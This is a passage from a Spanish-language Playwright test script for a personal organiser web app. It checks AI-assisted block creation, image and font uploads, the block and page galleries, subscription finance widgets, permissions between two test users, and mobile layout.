vale(await caja(otro, "pagina").getByRole("button", { name: "Gemini", exact: true }).getAttribute("aria-pressed") === "true", "la última que usaste queda elegida"); const cuadro = caja(otro, "pagina").locator(".cuadro-pedido"); await cuadro.screenshot({ path: "/fotos/cuadro-aviso.png" });
await caja(otro, "pagina").getByRole("button", { name: "Claude", exact: true }).click(); vale(await caja(otro, "pagina").locator(".estado-pedido").innerText() === "" && await caja(otro, "pagina").getByRole("button", { name: "Abrir en Claude" }).isVisible(), "elegir otra borra el aviso de la anterior"); vale((await otro.evaluate(() => window.abierto))[0].startsWith("https://gemini"), "y no la abre");
await cuadro.getByRole("button", { name: "Cerrar" }).click(); await ir(otro, "finanzas"); await crearEn(otro, "finanzas"); vale(await caja(otro, "finanzas").getByRole("button", { name: "Abrir en Gemini" }).isVisible(), "en otra página parte con la última que abriste"); await caja(otro, "finanzas").getByRole("button", { name: "Cerrar" }).click();
await otro.evaluate((c) => { location.hash = "#pagina:" + c; }, PIEZA); await otro.waitForTimeout(900); await crearEn(otro, "pagina"); await caja(otro, "pagina").getByRole("button", { name: "Claude", exact: true }).click();
{ await otro.evaluate(() => { window.escribe = navigator.clipboard.writeText; navigator.clipboard.writeText = () => Promise.reject(new Error("no")); }); const copia = cuadro.getByRole("button", { name: "Copiar pedido" });
  await copia.click(); await espera(() => cuadro.locator("pre").isVisible(), "si no se puede copiar, el pedido queda a la vista"); await otro.evaluate(() => { navigator.clipboard.writeText = window.escribe; });
  await copia.click(); await espera(async () => !await cuadro.locator("details").isVisible(), "y al copiar bien se va"); }
await caja(otro, "pagina").locator("textarea").fill(""); await otro.waitForTimeout(500); await cuadro.screenshot({ path: "/fotos/cuadro-claro.png" });
for (const [k, v] of [["tema", "oscuro"], ["estilo", "libreta"]]) { const era = await otro.evaluate(([k, v]) => { const d = document.documentElement.dataset, x = d[k]; d[k] = v; return x; }, [k, v]); await otro.waitForTimeout(500); await cuadro.screenshot({ path: `/fotos/cuadro-${v}.png` }); await otro.evaluate(([k, x]) => { if (x == null) delete document.documentElement.dataset[k]; else document.documentElement.dataset[k] = x; }, [k, era]); }
const s21 = await entrar(BETO, PIEZA, { celular: true }); await s21.setViewportSize({ width: 360, height: 800 });
await s21.waitForTimeout(6000); await crearEn(s21, "pagina"); await s21.waitForTimeout(1500);
const g = caja(s21, "pagina").getByRole("button", { name: "Gemini", exact: true });
console.log("  al abrir:", JSON.stringify(await g.evaluate((b) => ({ y: Math.round(b.getBoundingClientRect().top), alto: innerHeight }))));
await caja(s21, "pagina").locator("textarea").fill("Mis viajes, con lo que falta pagar"); await g.evaluate((b) => b.scrollIntoView({ block: "center" })); await s21.waitForTimeout(600);
vale(await seToca(g) && await seToca(caja(s21, "pagina").getByRole("button", { name: "Claude", exact: true })) && await s21.evaluate(() => document.documentElement.scrollWidth <= innerWidth), "en un celular de 360 caben y se tocan");
for (const x of ["Abrir en Claude", "Copiar pedido"]) vale(await seToca(caja(s21, "pagina").getByRole("button", { name: x, exact: true })), `y «${x}» también`);
await s21.screenshot({ path: "/fotos/abrir-ia-s21.png" }); await s21.close();
await caja(otro, "pagina").locator("textarea").fill(""); await caja(otro, "pagina").getByRole("button", { name: "Abrir en Claude", exact: true }).click();
vale((await caja(otro, "pagina").locator(".estado-pedido").innerText()).includes("Escribe primero"), "vacío, tampoco abre la IA");
await otro.close();
const VIAJE = "a0000000-0000-0000-0000-000000000004"; // otra carpeta de Ana, convertida en página
await rest(ANA, "disposiciones", { method: "POST", body: JSON.stringify({ owner_id: ANA, apartado: "pagina:" + VIAJE, columnas: [] }) });
await ana.evaluate((c) => import("/js/base.js").then((m) => { m.datos.disposiciones.set("pagina:" + c, []); location.hash = "#pagina:" + c; }), VIAJE); await ana.waitForTimeout(900);
await crearEn(ana, "pagina"); vale(await caja(ana, "pagina").locator("textarea").inputValue() === "", "en otra carpeta parte vacío");
await ana.evaluate((c) => { location.hash = "#pagina:" + c; }, CASA); await ana.waitForTimeout(900);
vale(await caja(ana, "pagina").locator("textarea").isHidden() && await caja(ana, "pagina").locator("textarea").inputValue() === "Mis gastos en « pagina »", "y al volver sigue lo escrito");
vale(await ana.evaluate(() => import("/js/crear-bloque.js").then((m) => m.pedidoAMedias())), "cerrado, lo escrito igual frena la recarga automática");
await crearEn(ana, "pagina"); const ej = caja(ana, "pagina").locator(".ejemplos-pedido button");
vale(await ej.first().isHidden(), "un ejemplo no pisa lo que escribiste");
await caja(ana, "pagina").locator("textarea").fill(""); await ej.first().click(); await ej.nth(1).click();
vale(await caja(ana, "pagina").locator("textarea").inputValue() === await ej.nth(1).innerText(), "vacío, se puede probar uno y otro"); await caja(ana, "pagina").getByRole("button", { name: "Cerrar" }).click();
await ana.getByRole("button", { name: "Editar página" }).click(); vale(await caja(ana, "pagina").isHidden(), "editando la página no se ofrece"); await ana.getByRole("button", { name: "Volver a como estaba" }).click();
const nueva = await entrar(ANA, CASA); await nueva.setViewportSize({ width: 1440, height: 820 }); await ir(nueva, "hoy"); await nueva.waitForTimeout(1500);
await crearEn(nueva, "hoy"); await nueva.waitForTimeout(1200); await nueva.screenshot({ path: "/fotos/crear-primera-vez.png" });
vale(await seToca(caja(nueva, "hoy").getByRole("button", { name: "Copiar pedido" })), "recién abierta la web, la primera vez también baja hasta el cuadro"); await nueva.close();
await ana.evaluate(() => { navigator.clipboard.writeText = () => Promise.reject(new Error("no")); }); await crearEn(ana, "pagina"); await caja(ana, "pagina").getByRole("button", { name: "Copiar pedido" }).click();
await espera(() => ana.evaluate(() => getSelection().toString().includes("guia_de_bloques")), "si no se puede copiar, queda el texto marcado");
await ir(ana, "ajustes");
vale(!(await ana.locator("#ajustes .crear-bloque, #archivos .crear-bloque, #mapa .crear-bloque, #claves .crear-bloque").count()), "no está en Ajustes, Claves, Archivos ni el Mapa");

// ---------- 11. Imágenes y letras propias (paso 318) ----------
console.log("Con imágenes");
const CON_FOTO = `centro.dibujar('<img src="archivo:mi-foto" alt="foto" style="width:80px;box-shadow:0 9px 20px #0006;filter:saturate(2)"><p style="font-family:gloock">con foto</p><button data-accion="x">tocar</button>');`;
const conFoto = await ia(ANA, "crear_bloque", { nombre: "Fotos", codigo: CON_FOTO, dentro: "Casa" });
vale(conFoto.faltan_archivos?.endsWith("mi-foto"), "al crearlo, avisa qué archivo falta");
await ana.evaluate((c) => { location.hash = "#pagina:" + c; }, CASA); await ana.waitForTimeout(900);
await dice(ana, "Fotos", "con foto");
const letra = await ia(ANA, "guardar_imagen_o_letra", { bloque: conFoto.bloque, nombre: "gloock", datos: readFileSync(WEB + "/bloques/muestra/gloock.woff2").toString("base64") });
vale(letra.tipo === "font/woff2", "la IA guarda una letra " + JSON.stringify(letra.error ?? ""));
vale((await ia(ANA, "guardar_imagen_o_letra", { bloque: conFoto.bloque, nombre: "gloock", datos: readFileSync(WEB + "/bloques/muestra/gloock.woff2").toString("base64") })).error?.includes("ya tiene"), "y no puede reemplazarla");
vale((await ia(BETO, "guardar_imagen_o_letra", { bloque: conFoto.bloque, nombre: "otra", datos: readFileSync(WEB + "/bloques/muestra/gloock.woff2").toString("base64") })).error, "Beto no guarda nada en un bloque de Ana");
await releer(ana);
await ana.evaluate((id) => import("/js/bloques-panel.js").then((m) => m.abrirBloque(id)), conFoto.bloque);
await ana.getByText("Imágenes y letras (1)").waitFor();
await ana.locator("dialog[open] input[type=file]").setInputFiles({ name: "Mi Foto.webp", mimeType: "image/webp", buffer: readFileSync(WEB + "/bloques/muestra/cerros.webp") });
await ana.getByText("Imágenes y letras (2)").waitFor({ timeout: 8000 }).catch(() => {});
vale(await ana.locator("dialog[open]").getByText("mi-foto", { exact: true }).count() === 1, "la persona sube una foto y ve su nombre");
await ana.screenshot({ path: "/fotos/imagenes-y-letras.png" });
await ana.evaluate(() => { for (const d of document.querySelectorAll("dialog[open]")) d.close(); });
const seVe = (p) => espera(async () => { await releer(p); await tarjeta(p, "Fotos").scrollIntoViewIfNeeded({ timeout: 1000 }); return adentro(p, "Fotos").evaluate(() => document.images[0].naturalWidth > 0 && document.images[0].src.startsWith("blob:") && [...document.fonts].some((f) => f.family.includes("gloock") && f.status === "loaded"), null, { timeout: 1000 }); }, "el bloque muestra la foto y la letra, desde la base");
await seVe(ana);
vale((await rest(BETO, "bloque_archivos?select=nombre")).length === 0, "Beto no ve los archivos de un bloque que no le comparten");
await ana.evaluate((id) => import("/js/bloques-panel.js").then((m) => m.abrirBloque(id)), conFoto.bloque);
await ana.getByRole("button", { name: "Quitar «mi-foto»" }).click(); vale(await ana.getByText("Imágenes y letras (2)").count() === 1, "quitar pregunta antes"); await ana.getByRole("button", { name: "Quitar «mi-foto»" }).click();
await espera(async () => (await rest(ANA, "bloque_archivos?select=nombre")).length === 1, "y al confirmar se borra");
await ana.evaluate(() => { for (const d of document.querySelectorAll("dialog[open]")) d.close(); });
// La muestra: solo la cuenta dueña la tiene en la lista, y corre sin el SQL 0052.
const ofrece = (p) => p.evaluate(() => import("/js/programados.js").then((m) => m.programadosQueHay(() => false).some((b) => b.id === "muestra")));
vale(await ofrece(ana) && !(await ofrece(beto)), "la muestra visual se ofrece solo a la cuenta dueña");
const solo51 = await entrar(ANA, CASA, { sin52: true, celular: true }); await dice(solo51, "Fotos", "con foto");
vale(!(await solo51.locator("#mensaje").innerText()), "sin el SQL 0052 el bloque abre igual, sin la foto y sin avisos");
await solo51.getByRole("button", { name: "Editar página" }).click(); await solo51.getByRole("button", { name: "+ Bloque" }).click(); await solo51.getByRole("button", { name: "Programado", exact: true }).click();
await solo51.locator(".opcion-forma", { hasText: "Muestra visual" }).click(); await solo51.getByRole("button", { name: "Agregar a la página" }).click(); await solo51.getByRole("button", { name: "Listo" }).click();
await dice(solo51, "Muestra visual", "Refugio Los Coigües");
const entera = () => tarjeta(solo51, "Muestra visual").evaluate((t) => { const m = t.querySelector("iframe").getBoundingClientRect(), d = t.getBoundingClientRect(); return [Math.round(d.bottom - m.top), t.dataset.alto]; });
const boton = async () => { const [queda, alto] = await entera(), b = await adentro(solo51, "Muestra visual").evaluate(() => document.querySelector("button").getBoundingClientRect().bottom); return [Math.round(b), queda, alto]; };
for (const [ancho, altoVista, tema] of [[320, 700, "light"], [320, 700, "dark"], [1000, 800, "light"], [1000, 800, "dark"], [390, 844, "light"]]) {
  await solo51.setViewportSize({ width: ancho, height: altoVista }); await solo51.emulateMedia({ colorScheme: tema }); await tarjeta(solo51, "Muestra visual").scrollIntoViewIfNeeded(); await solo51.waitForTimeout(900);
  const [b, queda, alto] = await boton(); vale(b <= queda, `la muestra cabe hasta el botón a ${ancho} px ${tema} (botón ${b}, visible ${queda}, alto ${alto})`);
  await tarjeta(solo51, "Muestra visual").screenshot({ path: `/fotos/muestra-${ancho}-${tema}.png` });
}
await adentro(solo51, "Muestra visual").getByRole("button", { name: "Ver otra hora" }).click();
await dice(solo51, "Muestra visual", "Tocaste 1 vez"); await solo51.waitForTimeout(800); await solo51.screenshot({ path: "/fotos/muestra-celular.png" });
vale(await solo51.evaluate(() => document.documentElement.scrollWidth <= innerWidth), "y nada se desborda");

// ---------- 12. Sin el SQL la web sigue igual ----------
const sin = await entrar(ANA, CASA, { sinSql: true }); await sin.waitForTimeout(2500);
vale(await sin.locator(".cuerpo-pagina > .grupo-carpeta:not(.programado)").count() >= 1 && !(await sin.locator("#mensaje").innerText()), "sin el SQL 0051 la página se ve y no hay avisos de error");
vale(!(await (await menuDePagina(sin, "pagina")).innerText()).includes("Crear bloque"), "y no ofrece crear bloques");
for (const [n, p] of Object.entries({ ana, cel, beto, sin, tel, solo51 })) vale(!p.errores.length, `sin errores en ${n} ${p.errores.join(" / ").slice(0, 300)}`);
// ---------- 13. La galería de bloques listos (paso 343) ----------
console.log("La galería");
for (const [clase, valor] of [["gasto", 12500], ["gasto", 4300], ["ingreso", 90000]]) await rest(ANA, "registros", { method: "POST", body: JSON.stringify({ owner_id: ANA, clase, valor, titulo: clase, fecha: new Date().toISOString() }) });
const DIAS = ["lunes", "martes", "miércoles", "jueves", "viernes", "sábado", "domingo"], mas = (n) => new Date(Date.parse(new Date().toLocaleDateString("sv-SE", { timeZone: "America/Santiago" }) + "T12:00:00Z") + n * 864e5).toISOString().slice(0, 10);
const nombreDia = (n) => DIAS[(new Date(mas(n) + "T12:00:00Z").getUTCDay() + 6) % 7];
const nuevo = async (clave, titulo, fecha, props) => rest(ANA, "nodos", { method: "POST", body: JSON.stringify({ owner_id: ANA, tipo_id: (await rest(ANA, `tipos?select=id&clave=eq.${clave}&owner_id=is.null`))[0].id, titulo, fecha, props, padre_id: CASA, ...(clave === "tarea" && { estado: "Por hacer" }) }) });
await nuevo("tarea", "Sacar la basura", mas(0) + "T00:00:00Z", { repeticion: "Semanal" });
await nuevo("evento", "Clase de yoga", mas(-13) + "T00:00:00Z", { repite: "Cada semana", excepto: mas(1) });
await nuevo("habito", "Tomar agua", null, { veces: 2 });
await nuevo("habito", "Gimnasio", null, { dias: nombreDia(2) });
const gal = await entrar(ANA, CASA), galCel = await entrar(ANA, CASA, { celular: true });
const abrirGal = async (p, a) => { await (await menuDePagina(p, a)).getByText("Elegir de la galería", { exact: true }).click(); return p.locator("dialog.dialogo-forma"); };
const mias = async () => rest(ANA, "bloques?select=id,nombre,pagina_id,archivado&nombre=like.Tareas de la semana*&archivado=is.false");
let dlg = await abrirGal(gal, "pagina");
await dlg.getByRole("button", { name: "Tareas de la semana" }).click();
await espera(async () => (await dlg.locator(".previa-forma iframe").contentFrame().locator("body").innerText({ timeout: 1000 })).length > 5, "la vista previa corre");
vale((await mias()).length === 0, "mirar no guarda nada");
await gal.screenshot({ path: "/fotos/galeria-pc.png" });
for (const n of ["Gastos del mes", "Lo que entra y lo que sale", "Rachas de hábitos", "Lo que viene"]) {
  await dlg.locator(".opcion-forma", { has: gal.locator("b", { hasText: n }) }).click(); await gal.waitForTimeout(1500);
  const t = await dlg.locator(".previa-forma iframe").contentFrame().locator("body").innerText({ timeout: 3000 }).catch(() => "");
  vale(t.length > 3 && !(await dlg.locator(".previa-forma").innerText()).includes("se detuvo"), `«${n}» se dibuja: ${t.replace(/\s+/g, " ").slice(0, 80)}`);
  await gal.screenshot({ path: `/fotos/galeria-${n.split(" ")[0]}.png` });
}
await dlg.getByRole("button", { name: "Tareas de la semana" }).click();
await dlg.getByRole("button", { name: "Agregar a la página" }).click();
await espera(async () => (await mias()).length === 1, "agregar guarda una copia");
const [copia] = await mias();
const [perm] = await rest(ANA, "bloque_permisos?select=encendido,internet,escribir,visto&bloque_id=eq." + copia.id);
vale(perm.encendido && perm.visto && !perm.internet && !perm.escribir, "encendida, sin internet y sin escribir: " + JSON.stringify(perm));
await espera(async () => (await tarjeta(gal, "Tareas de la semana").count()) === 1, "queda en la página");
vale((await (await (async () => { await tarjeta(gal, "Tareas de la semana").getByRole("button", { name: /Ajustar/ }).click(); return gal.locator(".menu-contextual"); })()).innerText()).includes("Pedir un cambio"), "la copia ofrece «Pedir un cambio»");
await gal.keyboard.press("Escape");
await gal.goto("http://127.0.0.1:8080/#hoy"); await gal.waitForSelector("#hoy .columnas", { timeout: 30_000 });
await gal.evaluate(() => { for (const d of document.querySelectorAll("dialog[open]")) d.close(); });
dlg = await abrirGal(gal, "hoy");
await dlg.locator("[data-id=lo-que-viene]").click();
await dlg.getByRole("button", { name: "Agregar a la página" }).click();
await espera(async () => (await gal.locator("#hoy .programado", { hasText: "Lo que viene" }).count()) === 1, "en una página fija también queda puesta");
await dlg.waitFor({ state: "hidden" }); // el cuadro se cierra un poco después de que el bloque aparece
const leeBloque = async (d, p, nombre) => { await d.locator(".opcion-forma", { has: p.locator("b", { hasText: nombre }) }).click(); await p.waitForTimeout(1800); return (await d.locator(".previa-forma iframe").contentFrame().locator("body").innerText({ timeout: 3000 })).replace(/\s+/g, " "); };
dlg = await abrirGal(gal, "hoy");
const t1 = await leeBloque(dlg, gal, "Tareas de la semana"); vale(/Hoy.*Sacar la basura/.test(t1) && !t1.includes("Atrasadas"), "la de hoy sale en Hoy: " + t1); await gal.screenshot({ path: "/fotos/datos-tareas.png" });
const t2 = await leeBloque(dlg, gal, "Lo que viene"); vale(/8 días Clase de yoga/.test(t2), "el evento semanal salta la excepción: " + t2);
const t3 = await leeBloque(dlg, gal, "Rachas de hábitos"); vale(t3.includes("Marcar 0/2") && t3.includes("Hoy no toca"), "veces y días: " + t3); await gal.screenshot({ path: "/fotos/datos-rachas.png" });
await dlg.getByRole("button", { name: "Cancelar" }).click();
await galCel.setViewportSize({ width: 360, height: 740 });
dlg = await abrirGal(galCel, "pagina").catch(() => null);
if (dlg) { await leeBloque(dlg, galCel, "Tareas de la semana"); await galCel.screenshot({ path: "/fotos/galeria-celular.png" }); vale(await galCel.evaluate(() => document.documentElement.scrollWidth <= innerWidth), "en el celular no se desborda"); }
// ---------- 14. La galería de páginas ----------
console.log("La galería de páginas");
const abrirPags = async (p) => { await (await menuDePagina(p, "pagina")).getByText("Galería de páginas", { exact: true }).click(); return p.locator("dialog.dialogo-forma"); };
const paginasDe = async (n) => rest(ANA, `nodos?select=id,titulo,archivado&titulo=like.${n}*&archivado=is.false&order=titulo`);
const filas = async (id) => rest(ANA, `disposiciones?select=apartado,columnas&apartado=in.(pagina:${id},carpeta:${id})`);
await gal.goto("http://127.0.0.1:8080/#pagina:" + CASA); await gal.waitForSelector("#pagina .cuerpo-pagina", { timeout: 30_000 });
let gp = await abrirPags(gal);
await gp.getByRole("button", { name: "Mi plata" }).click(); await gal.waitForTimeout(2500);
vale(await gp.locator(".previa-pagina .grupo-carpeta").count() === 3, "la vista previa trae sus 3 bloques");
await espera(async () => (await gp.locator(".previa-pagina iframe").first().contentFrame().locator("body").innerText({ timeout: 1000 })).length > 5, "y corren con tus datos");
vale((await paginasDe("Mi plata")).length === 0, "mirar no crea nada");
await gal.screenshot({ path: "/fotos/paginas-pc.png" });
await gp.getByRole("button", { name: "Agregar a mi barra" }).click();
await espera(async () => (await gal.locator('#dock [data-pagina]', { hasText: "Mi plata" }).count()) === 1, "queda en la barra");
await espera(async () => (await gal.locator("#pagina .cuerpo-pagina .programado").count()) === 3, "se abre con sus 3 bloques");
await gp.waitFor({ state: "hidden" });
const comoQueda = () => gal.locator("#pagina .cuerpo-pagina > .grupo-carpeta").evaluateAll((xs) => xs.map((x) => `${x.querySelector("h4")?.childNodes[0]?.textContent}|${x.dataset.ancho}x${x.dataset.alto}`));
const queda = await comoQueda();
vale(queda.join() === "Lo que entró y salió|4x2,Gastos del mes|2x2,Lo que entra y lo que sale|2x2,Guardado en esta página|undefinedxundefined" || queda.slice(0, 3).every((x, i) => x.startsWith(["Lo que entró", "Gastos del mes", "Lo que entra"][i])) && queda[3].startsWith("Guardado"), "en orden: " + queda.join(" / "));
vale(await gal.locator("#pagina .nuevo-bloque").count() === 1, "con «+ Nuevo aquí» para lo que se guarde en ella");
await gal.waitForTimeout(3000); await gal.screenshot({ path: "/fotos/pagina-nueva-pc.png" });
await gal.reload(); await gal.waitForSelector("#pagina .cuerpo-pagina .programado", { timeout: 30_000 });
await espera(async () => (await comoQueda()).join() === queda.join(), "al recargar queda igual");
const [primera] = await paginasDe("Mi plata");
vale((await filas(primera.id)).length === 2 && !(await rest(ANA, "bloques?select=id&pagina_id=eq." + primera.id)).length, "guardada la vista y la página, sin bloques pendientes");
gp = await abrirPags(gal);
await gp.getByRole("button", { name: "Mi plata" }).click(); await gp.getByRole("button", { name: "Agregar a mi barra" }).click();
await espera(async () => (await paginasDe("Mi plata")).length === 2, "dos veces son dos páginas");
await gp.waitFor({ state: "hidden" });
const ids = (await Promise.all((await paginasDe("Mi plata")).map((p) => filas(p.id)))).flatMap((f) => f.find((x) => x.apartado.startsWith("carpeta:")).columnas.map((s) => s.programado).filter(Boolean));
vale(ids.length === 6 && new Set(ids).size === 6, "con copias aparte");
let veces = 0;
await gal.route("**/rpc/guardar_bloque", (r) => (++veces === 2 ? r.fulfill({ status: 500, contentType: "application/json", body: '{"message":"falla de prueba"}' }) : r.fallback()));
gp = await abrirPags(gal);
await gp.getByRole("button", { name: "Suscripciones" }).click(); await gp.getByRole("button", { name: "Agregar a mi barra" }).click();
await espera(async () => (await gal.locator("#mensaje").innerText()).includes("falla de prueba"), "si falla, lo dice");
vale((await paginasDe("Suscripciones")).length === 0 && (await gal.locator('#dock [data-pagina]', { hasText: "Suscripciones" }).count()) === 0, "y no deja página a medias");
vale(!(await rest(ANA, "bloques?select=id&nombre=eq.Suscripciones este mes&archivado=is.false")).length, "ni copias sueltas");
await gal.unroute("**/rpc/guardar_bloque");
await gp.getByRole("button", { name: "Cancelar" }).click();
await galCel.goto("http://127.0.0.1:8080/#pagina:" + CASA); await galCel.waitForSelector("#pagina .cuerpo-pagina", { timeout: 30_000 });
await galCel.evaluate(() => { for (const d of document.querySelectorAll("dialog[open]")) d.close(); });
await galCel.evaluate(() => import("/js/galeria-paginas.js").then((m) => m.abrirGaleriaDePaginas())); // en una página llena el dedo no halla fondo: se abre directo
const gpc = galCel.locator("dialog.dialogo-forma").last(); await galCel.waitForTimeout(2500);
await galCel.screenshot({ path: "/fotos/paginas-celular.png" });
vale(await galCel.evaluate(() => document.documentElement.scrollWidth <= innerWidth) && await gpc.evaluate((d) => d.scrollWidth <= d.clientWidth + 1), "en el celular (360) no se desborda");
await gpc.getByRole("button", { name: "Cancelar" }).click();
for (const [n, p] of Object.entries({ gal, galCel })) vale(!p.errores.filter((e) => !e.includes("500")).length, `sin errores en ${n} ${p.errores.join(" / ").slice(0, 300)}`);
// ---------- Paso 360: «Suscripciones este mes» de Finanzas es ahora un bloque: dice lo mismo que la ventana fija ----------
console.log("Finanzas: el bloque contra la ventana de antes");
{
  const hoy = new Date().toLocaleDateString("sv-SE"), mes = hoy.slice(0, 8);
  const [tipo] = await rest(ANA, "tipos?select=id&clave=eq.suscripcion&owner_id=is.null");
  const sub = (titulo, props) => ({ tipo_id: tipo.id, titulo, props: { activa: true, periodo: "Mensual", ...props } });
  await rest(ANA, "nodos", { method: "POST", body: JSON.stringify([
    sub("Música <b>", { precio: 4990, fecha_cobro: mes + "01" }), sub("Video", { precio: 7990, fecha_cobro: "2025-01-31" }),
    sub("Gimnasio", { precio: 5000, periodo: "Semanal", fecha_cobro: mes + "03" }), sub("Dominio", { precio: 12000, periodo: "Anual", fecha_cobro: "2025-" + hoy.slice(5, 7) + "-15" }),
    sub("Nube", { precio: 1990 }), sub("Misma fecha", { precio: 1000, fecha_cobro: mes + "01" }), sub("Pausada", { precio: 99999, activa: false, fecha_cobro: mes + "02" })]) });
  await rest(ANA, "registros", { method: "POST", body: JSON.stringify({ clase: "gasto", titulo: "Compra NUBE Las Condes", valor: 1990, unidad: "CLP", fecha: "2025-03-20T15:00:00Z" }) });
  const de = (x) => ({ texto: x.textContent.replace(/\s+/g, ""), dias: [...x.querySelectorAll('[role="img"] span')].map((d) => [d.textContent, d.className, d.title].join("|")) });
  for (const [p, n] of [[gal, "PC"], [galCel, "celular"]]) {
    await p.setViewportSize(n === "PC" ? { width: 1280, height: 800 } : { width: 360, height: 740 });
    await p.goto("http://127.0.0.1:8080/#finanzas"); await p.reload(); await p.waitForSelector("#finanzas .tarjeta-bloque", { timeout: 30_000 });
    await p.evaluate(() => { for (const d of document.querySelectorAll("dialog[open]")) d.close(); });
    await p.locator("#finanzas .tarjeta-bloque", { hasText: "Suscripciones" }).click();
    const ventana = p.locator("#finanzas .w-este-mes");
    await ventana.scrollIntoViewIfNeeded();
    const cuerpo = async () => (await (await ventana.locator("iframe").elementHandle())?.contentFrame())?.locator("#bloque");
    await espera(async () => (await (await cuerpo())?.innerText())?.includes("al mes"), "el bloque se dibuja en Finanzas, " + n);
    const fija = await p.evaluate(`(async () => { const { esteMes } = await import("/js/finanzas.js"); const v = document.createElement("div"); esteMes(v)(); return (${de})(v); })()`);
    const bloque = await (await cuerpo()).evaluate(de);
    vale(JSON.stringify(bloque) === JSON.stringify(fija), "dice y marca lo mismo que la fija, " + n + ": " + (JSON.stringify(bloque) === JSON.stringify(fija) ? fija.texto.slice(0, 90) : JSON.stringify([fija, bloque])));
    await ventana.screenshot({ path: `/fotos/finanzas-bloque-${n}.png` });
    await p.evaluate(async () => { const { esteMes } = await import("/js/finanzas.js"); const x = document.querySelector("#finanzas .w-este-mes"), v = x.cloneNode(false); v.id = "fija"; x.after(v); esteMes(v)(); });
    await p.locator("#fija").screenshot({ path: `/fotos/finanzas-fija-${n}.png` });
    await p.evaluate(() => document.getElementById("fija").remove());
  }
  await gal.setViewportSize({ width: 1280, height: 800 });
  const caja = gal.locator("#finanzas .w-este-mes iframe");
  await gal.goto("http://127.0.0.1:8080/#finanzas"); await gal.reload(); await gal.waitForSelector("#finanzas .tarjeta-bloque", { timeout: 30_000 });
  await gal.locator("#finanzas .tarjeta-bloque", { hasText: "Suscripciones" }).click(); await caja.waitFor();
  const editar = gal.locator("#finanzas .editar-apartado");
  for (let i = 0; i < 2; i++) { await editar.click(); await gal.waitForTimeout(1500); await editar.click(); await gal.waitForTimeout(1500); }
  await gal.locator("#finanzas .w-este-mes").scrollIntoViewIfNeeded(); await gal.waitForTimeout(1500);
  vale(await caja.count() === 1 && !(await gal.locator("#finanzas .w-este-mes").innerText()).includes("se detuvo"), "entrar y salir de «Editar apartado» no lo detiene");
  const color = async () => (await (await caja.elementHandle()).contentFrame()).locator(".cobro, .cobrado").first().evaluate((x) => getComputedStyle(x).backgroundColor);
  const claro = await color();
  await gal.evaluate(() => { document.documentElement.dataset.tema = "oscuro"; });
  await espera(async () => (await color()) !== claro, "en oscuro el color se aclara");
  const apagar = async (p_apagado) => { await rest(ANA, "rpc/apagar_bloques", { method: "POST", body: JSON.stringify({ p_cual: "todos", p_apagado }) }); await releer(gal); };
  await apagar(true);
  await espera(async () => (await caja.count()) === 0 && (await gal.locator("#finanzas .w-este-mes .mes-cobros").count()) === 1, "con todos los bloques apagados vuelve la ventana de antes");
  await apagar(false);
  await espera(async () => (await caja.count()) === 1 && (await gal.locator("#finanzas .w-este-mes .mes-cobros").count()) === 0, "y al encenderlos vuelve el bloque");
}
// ---------- «En un año» y «Pausadas» son bloques, con el menú de cada cosa ----------
console.log("Finanzas: En un año y Pausadas");
{
  const texto = (x) => [...x.querySelectorAll("b, span, small, button, p")].filter((e) => !e.querySelector("b, span, small, button, p") && !e.closest("h3")).map((e) => e.textContent.replace(/\s+/g, "")).filter(Boolean).join("|");
  const VENTANAS = [["en-un-ano", "enUnAno"], ["pausadas", "suscripcionesPausadas"]];
  const cuerpo = async (v) => (await (await v.locator("iframe").elementHandle())?.contentFrame())?.locator("#bloque");
  const ventana = (p, w) => p.locator(`#finanzas .w-${w}`);
  const abrir = async (p) => { await p.goto("http://127.0.0.1:8080/#finanzas"); await p.reload(); await p.waitForSelector("#finanzas .tarjeta-bloque", { timeout: 30_000 }); await p.evaluate(() => { for (const d of document.querySelectorAll("dialog[open]")) d.close(); }); await p.locator("#finanzas .tarjeta-bloque", { hasText: "Suscripciones" }).click(); };
  for (const [p, n] of [[gal, "PC"], [galCel, "celular"]]) {
    await p.setViewportSize(n === "PC" ? { width: 1280, height: 800 } : { width: 360, height: 740 }); await abrir(p);
    for (const [w, funcion] of VENTANAS) {
      const v = ventana(p, w); await v.scrollIntoViewIfNeeded();
      await espera(async () => (await (await cuerpo(v))?.innerText())?.trim(), `${w} se dibuja, ${n}`);
      // La de antes, hecha al lado con su mismo título; en Pausadas, lo que iba junto al título el bloque lo dice adentro.
      const fija = await p.evaluate(`(async () => { const f = await import("/js/finanzas.js"); const x = document.querySelector("#finanzas .w-${w}"), v = x.cloneNode(false); v.id = "fija-${w}"; const h = x.querySelector("h3").cloneNode(true); v.append(h); v.sub = h.querySelector("small"); x.after(v); f.${funcion}(v)(); const t = (${texto})(v), s = v.sub.textContent.replace(/\\s+/g, ""); return [s, t].filter(Boolean).join("|"); })()`);
      await p.locator(`#fija-${w}`).screenshot({ path: `/fotos/fija-${w}-${n}.png` });
      await p.evaluate((i) => document.getElementById(i).remove(), "fija-" + w);
      const bloque = await (await cuerpo(v)).evaluate(texto);
      vale(bloque === fija, `${w} dice lo mismo que la de antes, ${n}: ${bloque === fija ? fija.slice(0, 80) : JSON.stringify([fija, bloque])}`);
      vale(await v.locator("h3").count() === 1, `${w} conserva su título, ${n}`);
      await v.screenshot({ path: `/fotos/bloque-${w}-${n}.png` });
    }
  }
  { // con el dedo apretado, en el celular
    await abrir(galCel); const v = ventana(galCel, "pausadas"); await v.scrollIntoViewIfNeeded();
    await espera(async () => (await (await cuerpo(v))?.innerText())?.includes("Activar"), "en el celular, la lista de pausadas");
    const li = v.locator("iframe").contentFrame().locator("li b").first(); await li.evaluate((x) => x.scrollIntoView({ block: "center" })); await galCel.waitForTimeout(800);
    const r = await li.boundingBox(), dedo = await galCel.context().newCDPSession(galCel);
    await dedo.send("Input.dispatchTouchEvent", { type: "touchStart", touchPoints: [{ x: r.x + 4, y: r.y + 4 }] }); await galCel.waitForTimeout(900); await dedo.send("Input.dispatchTouchEvent", { type: "touchEnd", touchPoints: [] });
    await espera(async () => (await galCel.getByRole("menuitem", { name: "Cambiar el nombre" }).count()) === 1, "mantener el dedo en una pausada abre su menú");
    vale((await rest(ANA, "nodos?select=props&titulo=eq.Pausada"))[0].props.activa === false, "y no tocó «Activar»");
    await galCel.screenshot({ path: "/fotos/menu-cosa-celular.png" }); await galCel.keyboard.press("Escape");
  }
  await gal.setViewportSize({ width: 1280, height: 800 }); await abrir(gal);
  const anual = ventana(gal, "en-un-ano"), paus = ventana(gal, "pausadas"); await paus.scrollIntoViewIfNeeded();
  const enBloque = async (v) => (await (await v.locator("iframe").elementHandle()).contentFrame()).locator("body");
